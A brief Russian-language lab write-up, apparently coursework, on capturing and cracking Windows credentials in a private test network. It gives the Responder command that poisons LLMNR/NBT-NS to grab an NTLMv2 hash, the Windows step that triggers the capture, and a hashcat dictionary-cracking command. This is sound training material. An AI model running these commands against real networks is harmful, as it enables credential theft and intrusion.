# Лабораторная 4.2 — SMB-Relay

- **Атакующий (Mac):** 192.168.0.154
- **Жертва (Windows):** 192.168.0.189

---

## 4.2.1 Перехват NTLMv2-хеша (Responder)
Используем Responder для отравления LLMNR/NBT-NS запросов и перехвата аутентификации.

**Запуск на Mac:**
```bash
sudo python3 Responder.py -I en0 -i 192.168.0.154 -v
```

**Триггер на Windows:**
В проводнике обращаемся к несуществующему ресурсу: `\\192.168.0.154\share`

**Пруф:** [Лог Responder с перехваченным хешем](./proof/responder-output.txt)

---

## 4.2.2 Расшифровка хеша (hashcat)
Брутфорс полученного NetNTLMv2 хеша по словарю.

**Запуск:**
```bash
hashcat -m 5600 hash.txt dict.txt
```

**Пруф:** [Лог hashcat с расшифрованным паролем](./proof/hashcat-output.txt)